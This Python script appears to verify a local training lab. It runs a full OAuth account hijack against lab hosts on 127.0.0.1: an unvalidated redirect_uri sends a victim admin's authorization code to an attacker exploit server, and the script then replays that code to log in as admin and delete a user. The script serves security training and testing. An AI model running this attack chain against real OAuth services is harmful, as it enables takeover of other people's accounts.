#!/usr/bin/env python3
"""
Verify: OAuth account hijacking via redirect_uri.

Mirrors the official solution:
  1. Log in with your social account (wiener:peter) via the blog → observe
     the /auth request and note that redirect_uri is NOT validated.
  2. Send /auth yourself with redirect_uri = the exploit server → the code
     leaks into the exploit access log.
  3. Deliver an IFRAME (simulated here by the victim's browser hitting the
     crafted /auth URL) → the ADMIN's code lands in the log.
  4. Feed the stolen code to the blog's /oauth-callback → you are the admin.
  5. Delete carlos.
"""
import http.cookiejar
import urllib.parse
import urllib.request

BASE = "http://127.0.0.1:4300"
BLOG = "blog.lvh.me:4300"
SOCIAL = "social.lvh.me:4300"
EXPLOIT = "exploit.lvh.me:4300"


class _NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


class Browser:
    def __init__(self):
        self.jar = http.cookiejar.CookieJar()
        self.opener = urllib.request.build_opener(
            urllib.request.HTTPCookieProcessor(self.jar), _NoRedirect())

    def _send(self, host, path, data=None):
        req = urllib.request.Request(f"{BASE}{path}", data=data)
        req.add_header("Host", host)
        try:
            resp = self.opener.open(req, timeout=8)
            return resp.status, resp.headers.get("Location"), resp.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as e:
            return e.code, (e.headers.get("Location") if e.headers else None), \
                e.read().decode("utf-8", "replace")

    def follow(self, host, path, data=None):
        cur_host, cur_path = host, path
        for _ in range(10):
            st, loc, body = self._send(cur_host, cur_path, data)
            data = None
            if st not in (301, 302, 303) or not loc:
                return st, cur_host, cur_path, body
            parsed = urllib.parse.urlparse(loc)
            if parsed.netloc:
                cur_host = parsed.netloc
                cur_path = urllib.parse.urlunparse(("", "", parsed.path, "",
                                                   parsed.query, ""))
            else:
                cur_path = loc
        return st, cur_host, cur_path, body

    def get(self, host, path):
        return self.follow(host, path)

    def post(self, host, path, fields):
        return self.follow(host, path, urllib.parse.urlencode(fields).encode())


def main():
    attacker = Browser()

    # 1) log in with social media (wiener) and observe the flow
    st, h, p, body = attacker.get(BLOG, "/social-login")
    st, h, p, body = attacker.post(SOCIAL, "/social-login-do",
                                   {"username": "wiener", "password": "peter",
                                    "redirect_uri": f"http://{BLOG}/oauth-callback",
                                    "client_id": "lab-blog-client"})
    print(f"[1] social login -> {st} ({'Logged in as <b>wiener</b>' in body})")
    attacker.get(BLOG, "/logout")

    # 2) craft /auth with redirect_uri = exploit server (NOT validated)
    q = urllib.parse.urlencode({
        "client_id": "lab-blog-client",
        "redirect_uri": f"http://{EXPLOIT}/leak",
        "response_type": "code",
        "scope": "openid profile email"})
    st, loc, body = attacker._send(SOCIAL, f"/auth?{q}")
    print(f"[2] /auth with attacker redirect_uri -> {st}")
    print(f"    Location: {(loc or '')[:70]}...  (code leaked = {'code=' in (loc or '')})")
    # follow the redirect like a browser → the code lands in the access log
    if loc:
        parsed = urllib.parse.urlparse(loc)
        attacker.get(parsed.netloc, urllib.parse.urlunparse(
            ("", "", parsed.path, "", parsed.query, "")))

    # 3) the VICTIM (admin, active social session) "loads the iframe":
    victim = Browser()
    victim.post(SOCIAL, "/social-login-do",
                {"username": "admin", "password": "adminpass",
                 "redirect_uri": f"http://{BLOG}/oauth-callback",
                 "client_id": "lab-blog-client"})
    st, loc, body = victim._send(SOCIAL, f"/auth?{q}")
    print(f"[3] victim /auth (iframe) -> {st}, Location: {(loc or '')[:60]}...")
    # the victim's browser follows the redirect → their code hits the log
    if loc:
        parsed = urllib.parse.urlparse(loc)
        victim.get(parsed.netloc, urllib.parse.urlunparse(
            ("", "", parsed.path, "", parsed.query, "")))

    # 4) read the stolen code from the exploit access log
    st, h, p, body = attacker.get(EXPLOIT, "/log")
    import re
    codes = re.findall(r"code=([0-9a-f]+)", body)
    stolen = codes[-1] if codes else None
    print(f"[4] exploit log shows {len(codes)} leaked code(s); stolen admin code = {stolen}")

    # 5) use the stolen code on the blog callback → logged in as admin
    st, h, p, body = attacker.get(BLOG, f"/oauth-callback?code={stolen}")
    admin_ok = "Logged in as <b>admin</b>" in body
    print(f"[5] /oauth-callback with stolen code -> {st}: admin? {admin_ok}")
    st, h, p, body = attacker.get(BLOG, "/admin/delete?username=carlos")
    solved = "Congratulations" in body
    print(f"[6] delete carlos -> {st}: solved = {solved}")

    print("\nRESULT:", "SOLVED" if (stolen and admin_ok and solved) else "RETRY")


if __name__ == "__main__":
    main()